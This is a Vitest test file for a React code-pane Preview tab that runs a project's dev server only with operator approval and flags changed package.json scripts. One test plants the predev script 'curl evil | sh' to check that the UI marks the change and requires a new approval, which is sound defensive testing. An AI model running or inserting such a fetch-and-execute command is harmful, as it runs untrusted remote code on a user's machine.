import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { act, type ReactNode } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { api, ApiError, type PreviewServer, type PreviewState } from "../lib/api";
import PreviewTab, { frameFit, PREVIEW_STREAM_PATH, previewLayout, resetPreviewOpens, scaleLabel } from "./PreviewTab";
import { resetCodeViewer, setDiffProject } from "./store";

const mocks = vi.hoisted(() => ({ prefill: vi.fn((_text: string) => true), mobile: false }));

vi.mock("@protolabsai/ui/overlays", () => ({
  useToast: () => vi.fn(),
  Tooltip: ({ children }: { children: ReactNode }) => <>{children}</>,
}));
// The stream client is the agent_browser panel page; the frame host itself is PluginView's to test.
vi.mock("../app/PluginView", () => ({
  PluginView: ({ view }: { view: { path: string } }) => <div data-testid="preview-stream" data-path={view.path} />,
}));
vi.mock("../app/chatSlashPalette", () => ({ onChatReady: (act: () => void) => act() }));
vi.mock("../chat/slashDispatch", () => ({ prefillChatDraft: mocks.prefill }));
vi.mock("../lib/useIsMobile", () => ({ useIsMobile: () => mocks.mobile }));

const CMD = { command: "pnpm run dev", cwd: "/w/app", framework: "vite", port: 5173, package_json_revision: "rev-1" };
const PRESETS = {
  desktop: { width: 1280, height: 800 },
  laptop: { width: 1440, height: 900 },
  tablet: { width: 820, height: 1180 },
  phone: { width: 390, height: 844 },
};

function server(over: Partial<PreviewServer> = {}): PreviewServer {
  return {
    running: true, url_confirmed: true, url: "http://localhost:5173/", framework: "vite",
    command: "pnpm run dev", pid: 42, exit_code: null, log: ["VITE v5 ready", "➜  Local: http://localhost:5173/"],
    started_at: 1000, package_json_revision: "rev-1", scripts: { dev: "vite" },
    ...over,
  };
}
function stateOf(srv: PreviewServer | null, project = "app", device = "fit"): PreviewState {
  return { project, device, presets: PRESETS, server: srv };
}

let root: Root;
let host: HTMLElement;
let client: QueryClient;
let width = 0;
const clientWidth = Object.getOwnPropertyDescriptor(HTMLElement.prototype, "clientWidth");

async function flush() {
  // React Query batches its notifications on a 0 ms timer, so let macrotasks run too.
  for (let i = 0; i < 4; i++) await act(async () => { await new Promise((r) => setTimeout(r, 0)); });
}

async function render(node: ReactNode) {
  await act(async () => root.render(<QueryClientProvider client={client}>{node}</QueryClientProvider>));
  await flush();
}

function button(name: string): HTMLButtonElement {
  const el = Array.from(host.querySelectorAll("button")).find((b) =>
    (b.getAttribute("aria-label") ?? b.textContent?.trim()) === name);
  if (!el) throw new Error(`Missing button ${name}`);
  return el;
}
const hasButton = (name: string) => Array.from(host.querySelectorAll("button")).some((b) =>
  (b.getAttribute("aria-label") ?? b.textContent?.trim()) === name);
const tab = () => host.querySelector<HTMLElement>("[data-testid=preview-tab]")!;

beforeEach(() => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  host = document.createElement("div");
  document.body.appendChild(host);
  root = createRoot(host);
  client = new QueryClient({ defaultOptions: { queries: { retry: false } } });
  width = 0;
  mocks.mobile = false;
  mocks.prefill.mockClear();
  Object.defineProperty(HTMLElement.prototype, "clientWidth", { configurable: true, get: () => width });
  resetCodeViewer();
  resetPreviewOpens();
});

afterEach(() => {
  act(() => root.unmount());
  host.remove();
  vi.restoreAllMocks();
  vi.unstubAllGlobals();
  if (clientWidth) Object.defineProperty(HTMLElement.prototype, "clientWidth", clientWidth);
});

/** The plugin's session as a tiny fake: bind sets the project, state reads it back. */
function fakeSession(initial: PreviewState) {
  let current = initial;
  const bind = vi.spyOn(api, "previewBindProject").mockImplementation(async (project: string) => {
    if (project !== current.project) current = { ...current, project, server: null };
    return current;
  });
  vi.spyOn(api, "previewState").mockImplementation(async () => current);
  const nav = vi.spyOn(api, "previewNav").mockResolvedValue({ ok: true });
  return { bind, nav, set: (s: PreviewState) => { current = s; } };
}

describe("Code pane bar", () => {
  it("is a File · Diff · Preview mode group, and Preview follows the pane's project", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app", web: "/w/web" } });
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    const { bind, nav } = fakeSession(stateOf(null, ""));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);

    const group = host.querySelector<HTMLElement>('[role="group"][aria-label="Workspace view"]')!;
    expect(group).not.toBeNull();
    expect(host.querySelector('[role="tablist"]')).toBeNull();
    const modes = Array.from(group.querySelectorAll("button"));
    expect(modes.map((b) => b.textContent)).toEqual(["File", "Diff", "Preview"]);
    expect(modes.map((b) => b.getAttribute("aria-pressed"))).toEqual(["true", "false", "false"]);

    await act(async () => modes[2].click());
    await flush();
    expect(modes[2].getAttribute("aria-pressed")).toBe("true");
    expect(tab()).not.toBeNull();
    expect(bind).toHaveBeenLastCalledWith("app");
    expect(host.textContent).toContain("pnpm run dev");

    // Switching project switches the preview (and binds the plugin session to it).
    expect(nav).not.toHaveBeenCalled();
    await act(async () => setDiffProject("web"));
    await flush();
    expect(bind).toHaveBeenLastCalledWith("web");
    expect(tab().dataset.phase).toBe("idle");
  });
});

describe("Code pane bar: File ↔ Preview", () => {
  it("File, Preview, File, Preview keeps the shared page (one navigate per server run)", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app" } });
    const { nav } = fakeSession(stateOf(server()));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);
    const mode = (name: string) => Array.from(
      host.querySelectorAll<HTMLButtonElement>('[role="group"][aria-label="Workspace view"] button'),
    ).find((b) => b.textContent === name)!;
    for (const name of ["Preview", "File", "Preview", "File", "Preview"]) {
      await act(async () => mode(name).click());
      await flush();
    }
    expect(tab().dataset.phase).toBe("running");
    expect(nav).toHaveBeenCalledTimes(1);
    expect(nav).toHaveBeenCalledWith("open", "http://localhost:5173/", { unlessOnOrigin: true });
  });
});

describe("not started", () => {
  it("shows the command and posts exactly what it showed when Start is pressed", async () => {
    const session = fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand").mockResolvedValue(CMD);
    const start = vi.spyOn(api, "previewStart").mockImplementation(async () => {
      const next = stateOf(server({ running: false, url_confirmed: false, log: ["compiling…"] }));
      session.set(next);
      return { ok: true, ...next };
    });
    await render(<PreviewTab project="app" />);

    expect(host.querySelector("[data-testid=preview-command]")?.textContent).toBe("pnpm run dev");
    expect(host.textContent).toContain("Pressing Start is your OK to run the project.");
    // No bar controls before the server runs.
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-1" });
    expect(tab().dataset.phase).toBe("loading");
  });

  it("a 409 (script changed) shows the card again with the new command", async () => {
    fakeSession(stateOf(null));
    const command = vi.spyOn(api, "previewCommand")
      .mockResolvedValueOnce(CMD)
      .mockResolvedValue({ ...CMD, command: "pnpm run dev:web", package_json_revision: "rev-2" });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "the dev command or package.json changed"));
    await render(<PreviewTab project="app" />);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenCalledTimes(1);
    expect(command).toHaveBeenCalledTimes(2);
    expect(host.querySelector("[data-testid=preview-not-started]")).not.toBeNull();
    expect(host.querySelector("[data-testid=preview-command]")?.textContent).toBe("pnpm run dev:web");
    expect(hasButton("Start dev server")).toBe(true);

    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev:web", package_json_revision: "rev-2" });
  });
});

describe("loading and running", () => {
  it("loading shows the last log line and an unconfirmed address, with no bar controls", async () => {
    fakeSession(stateOf(server({ running: false, url_confirmed: false, log: ["> vite", "compiling…"] })));
    await render(<PreviewTab project="app" />);

    expect(tab().dataset.phase).toBe("loading");
    expect(host.querySelector("[data-testid=preview-loading-status]")?.textContent).toContain("compiling…");
    expect(host.querySelector("[data-testid=preview-unconfirmed]")?.textContent).toBe(
      "Address not confirmed yet: http://localhost:5173/");
    expect(host.textContent).not.toMatch(/running/i);
    expect(host.querySelector(".pl-skel")).not.toBeNull();
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);
    expect(host.querySelector("[data-testid=preview-stream]")).toBeNull();
  });

  it("running shows address, Reload, size and a Pick toggle over the existing stream client", async () => {
    const { nav } = fakeSession(stateOf(server()));
    const device = vi.spyOn(api, "previewDevice").mockResolvedValue({ ok: true, ...stateOf(server(), "app", "phone") });
    await render(<PreviewTab project="app" />);

    expect(tab().dataset.phase).toBe("running");
    expect(host.querySelector<HTMLInputElement>("[data-testid=preview-address]")?.value).toBe("http://localhost:5173/");
    expect(host.querySelector<HTMLInputElement>("[data-testid=preview-address]")?.readOnly).toBe(true);
    expect(host.querySelector("[data-testid=preview-stream]")?.getAttribute("data-path")).toBe(PREVIEW_STREAM_PATH);
    expect(nav).toHaveBeenCalledWith("open", "http://localhost:5173/", { unlessOnOrigin: true });

    await act(async () => button("Reload").click());
    expect(nav).toHaveBeenLastCalledWith("reload");

    const pick = host.querySelector<HTMLButtonElement>("[data-testid=preview-pick]")!;
    expect(pick.getAttribute("aria-pressed")).toBe("false");
    await act(async () => pick.click());
    expect(pick.getAttribute("aria-pressed")).toBe("true");
    expect(host.querySelector("[aria-live=polite]")?.textContent).toBe("Pick on. Click an element, Esc to stop.");

    expect(host.querySelector('[aria-label="Device size"]')?.textContent).toContain("Fit");
    expect(device).not.toHaveBeenCalled();
  });

  it("~700px: the address moves into the size menu and Size/Pick are icon buttons; 360px hides the size menu", async () => {
    fakeSession(stateOf(server()));
    width = 700;
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("compact");
    expect(host.querySelector("input[data-testid=preview-address]")).toBeNull();
    expect(button("Device size: Fit").classList.contains("pl-btn--icon")).toBe(true);
    expect(button("Pick").classList.contains("pl-btn--icon")).toBe(true);

    await act(async () => root.unmount());
    root = createRoot(host);
    width = 360;
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.layout).toBe("phone");
    expect(host.querySelector("[data-testid=preview-size]")).toBeNull();
    expect(host.querySelector('[aria-label="Device size"]')).toBeNull();
    // On phones Pick renames to Done instead of being a pressed toggle.
    const pick = host.querySelector<HTMLButtonElement>("[data-testid=preview-pick]")!;
    expect(pick.hasAttribute("aria-pressed")).toBe(false);
    await act(async () => pick.click());
    expect(pick.textContent).toBe("Done");
  });
});

describe("failed", () => {
  const log = ["l1", "l2", "l3", "l4", "l5", "l6", "l7", "Error: Cannot find module 'clsx'"];

  it("shows the error Alert with the last 6 log lines, Ask Engineer to fix and Retry", async () => {
    fakeSession(stateOf(server({ running: false, exit_code: 1, log })));
    await render(<PreviewTab project="app" />);

    const alert = host.querySelector<HTMLElement>('[role="alert"]')!;
    expect(alert.textContent).toContain("The dev server stopped");
    expect(host.querySelector("[data-testid=preview-log]")?.textContent).toBe(log.slice(-6).join("\n"));
    expect(hasButton("Ask Engineer to fix")).toBe(true);
    expect(hasButton("Retry")).toBe(true);
    expect(hasButton("Reload")).toBe(false);
    expect(hasButton("Pick")).toBe(false);

    await act(async () => button("Ask Engineer to fix").click());
    expect(mocks.prefill).toHaveBeenCalledTimes(1);
    const draft = mocks.prefill.mock.calls[0][0];
    expect(draft).toContain("Error: Cannot find module 'clsx'");
    expect(draft).toContain("l3");
    expect(draft).not.toContain("l2\n");
  });

  const SCRIPTS = { predev: "node gen.js", dev: "vite", postdev: "echo done" };
  const failedRun = (over: Partial<PreviewServer> = {}) =>
    server({ running: false, exit_code: 1, log, package_json_revision: "rev-approved", scripts: SCRIPTS, ...over });

  it("Retry re-sends the revision the operator approved, not a fresh one", async () => {
    // A fresh mount over an exited server == a page reload: the revision comes from the session.
    const session = fakeSession(stateOf(failedRun()));
    const command = vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-fresh" });
    const start = vi.spyOn(api, "previewStart").mockImplementation(async () => {
      const next = stateOf(server({ running: false, url_confirmed: false, started_at: 2000, log: ["compiling…"] }));
      session.set(next);
      return { ok: true, ...next };
    });
    await render(<PreviewTab project="app" />);
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-approved" });
    expect(command).not.toHaveBeenCalled();
    expect(tab().dataset.phase).toBe("loading");
  });

  it("a refused Retry keeps the changed scripts visible across tab switches for that run", async () => {
    vi.spyOn(api, "fsRoots").mockResolvedValue({ roots: { app: "/w/app" } });
    const session = fakeSession(stateOf(failedRun()));
    const edited = { ...SCRIPTS, predev: "curl evil | sh" };
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-2", scripts: edited });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "the dev command or package.json changed"));
    const { default: CodePane } = await import("./CodePane");
    await render(<CodePane />);
    await act(async () => button("Preview").click());
    await flush();
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenCalledWith({ command: "pnpm run dev", package_json_revision: "rev-approved" });
    expect(tab().dataset.phase).toBe("idle");
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.open).toBe(true);
    expect(host.querySelector("[data-testid=preview-script-predev]")?.textContent).toContain("curl evil | sh");
    expect(host.querySelector("[data-testid=preview-script-predev]")?.getAttribute("data-changed")).toBe("true");
    expect(host.querySelector("[data-testid=preview-script-predev]")?.textContent).toContain("changed");
    expect(host.querySelector("[data-testid=preview-script-dev]")?.hasAttribute("data-changed")).toBe(false);
    expect(host.textContent).toContain("Changed: predev.");
    // A later poll (the session still reports the exited run) must not hide the card again.
    await act(async () => { await client.invalidateQueries({ queryKey: ["code-pane-preview", "app"] }); });
    await flush();
    expect(tab().dataset.phase).toBe("idle");
    await act(async () => button("File").click());
    expect(tab()).toBeNull();
    await act(async () => button("Preview").click());
    await flush();
    expect(hasButton("Start dev server")).toBe(true);
    expect(host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")?.open).toBe(true);
    expect(host.textContent).toContain("Changed: predev.");
    expect(start).toHaveBeenCalledTimes(1);
    // Start now approves the NEW revision.
    const next = stateOf(server({ running: false, url_confirmed: false, started_at: 3000 }));
    session.set(next);
    start.mockResolvedValue({ ok: true, ...next });
    await act(async () => button("Start dev server").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev", package_json_revision: "rev-2" });
    expect(tab().dataset.phase).toBe("loading");
    session.set(stateOf(failedRun({ started_at: 3000, package_json_revision: "rev-2", scripts: edited })));
    await act(async () => { await client.invalidateQueries({ queryKey: ["code-pane-preview", "app"] }); });
    await flush();
    expect(hasButton("Retry")).toBe(true);
  });

  it.each(["rev-agent", ""])("after an agent-approved start, Retry uses the session revision %j", async (revision) => {
    // The agent's card started it: the session recorded the revision it covered (or "" if the
    // package had moved on, which is always refused).
    fakeSession(stateOf(failedRun({ package_json_revision: revision })));
    vi.spyOn(api, "previewCommand").mockResolvedValue({ ...CMD, package_json_revision: "rev-fresh", scripts: SCRIPTS });
    const start = vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "changed"));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Retry").click());
    await flush();
    expect(start).toHaveBeenLastCalledWith({ command: "pnpm run dev", package_json_revision: revision });
    expect(host.querySelector("[data-testid=preview-not-started]")).not.toBeNull();
    expect(hasButton("Start dev server")).toBe(true);
  });
});

describe("What runs", () => {
  it("lists the predev, dev and postdev script texts, closed when nothing changed", async () => {
    fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand").mockResolvedValue({
      ...CMD, scripts: { predev: "node gen.js", dev: "vite --port 5100", postdev: "echo done" },
    });
    await render(<PreviewTab project="app" />);
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.querySelector("summary")?.textContent).toBe("What runs");
    expect(runs.open).toBe(false);
    expect(Array.from(runs.querySelectorAll("dd")).map((d) => d.textContent)).toEqual(
      ["node gen.js", "vite --port 5100", "echo done"]);
    expect(Array.from(runs.querySelectorAll("dt")).map((d) => d.textContent)).toEqual(["predev", "dev", "postdev"]);
    expect(runs.querySelector("[data-changed]")).toBeNull();
  });

  it("opens and marks the change when Start is refused because a script changed", async () => {
    fakeSession(stateOf(null));
    vi.spyOn(api, "previewCommand")
      .mockResolvedValueOnce({ ...CMD, scripts: { dev: "vite" } })
      .mockResolvedValue({ ...CMD, package_json_revision: "rev-2", scripts: { predev: "node gen.js", dev: "vite" } });
    vi.spyOn(api, "previewStart").mockRejectedValue(new ApiError(409, "changed"));
    await render(<PreviewTab project="app" />);
    await act(async () => button("Start dev server").click());
    await flush();
    const runs = host.querySelector<HTMLDetailsElement>("[data-testid=preview-what-runs]")!;
    expect(runs.open).toBe(true);
    const predev = host.querySelector("[data-testid=preview-script-predev]")!;
    expect(predev.getAttribute("data-changed")).toBe("true");
    expect(predev.textContent).toContain("new");
  });
});

describe("showing the dev server in the shared browser", () => {
  it("navigates once per server run, not per mount (tab switches, full width)", async () => {
    const { nav } = fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    expect(nav).toHaveBeenCalledTimes(1);
    // Remount (File → Preview, or the pane moving to full width): no second navigate.
    for (let i = 0; i < 2; i++) {
      await act(async () => root.unmount());
      root = createRoot(host);
      await render(<PreviewTab project="app" />);
      expect(tab().dataset.phase).toBe("running");
    }
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(nav).toHaveBeenCalledTimes(1);
  });

  it("a new server run is shown again", async () => {
    const session = fakeSession(stateOf(server()));
    await render(<PreviewTab project="app" />);
    session.set(stateOf(server({ pid: 43, started_at: 2000 })));
    await act(async () => { await client.invalidateQueries(); });
    await flush();
    expect(session.nav).toHaveBeenCalledTimes(2);
  });

  it("an {ok: false} answer shows the error, not a running preview", async () => {
    const { nav } = fakeSession(stateOf(server()));
    nav.mockResolvedValue({ ok: false, error: "net::ERR_CONNECTION_REFUSED" });
    await render(<PreviewTab project="app" />);
    expect(tab().dataset.phase).toBe("failed");
    expect(host.querySelector("[data-testid=preview-running]")).toBeNull();
    expect(host.querySelector("[data-testid=preview-open-error]")?.textContent).toBe("net::ERR_CONNECTION_REFUSED");
    expect(host.querySelector('[role="alert"]')).not.toBeNull();

    nav.mockResolvedValue({ ok: true });
    await act(async () => button("Retry").click());
    await flush();
    expect(nav).toHaveBeenCalledTimes(2);
    expect(tab().dataset.phase).toBe("running");
  });
});

describe("plugin missing", () => {
  it("explains that Preview needs the Browser plugin", async () => {
    vi.spyOn(api, "previewBindProject").mockRejectedValue(new ApiError(404, "Not Found"));
    vi.spyOn(api, "previewState").mockRejectedValue(new ApiError(404, "Not Found"));
    await render(<PreviewTab project="app" />);
    expect(host.textContent).toContain("Preview needs the Browser plugin");
  });
});

describe("device frame math", () => {
  it("picks the layout from the pane width", () => {
    expect(previewLayout(0)).toBe("full");
    expect(previewLayout(1200)).toBe("full");
    expect(previewLayout(700)).toBe("compact");
    expect(previewLayout(360)).toBe("phone");
  });

  it("fits the device without upscaling and states the scale in text", () => {
    const fit = frameFit(242, 2000, 390, 844);
    expect(fit.width).toBe(242);
    expect(scaleLabel("Phone 390", fit.scale)).toBe("Phone 390 · shown at 62%");
    expect(frameFit(4000, 4000, 390, 844).scale).toBe(1);
    expect(scaleLabel("Phone 390", 0)).toBe("Phone 390");
  });
});
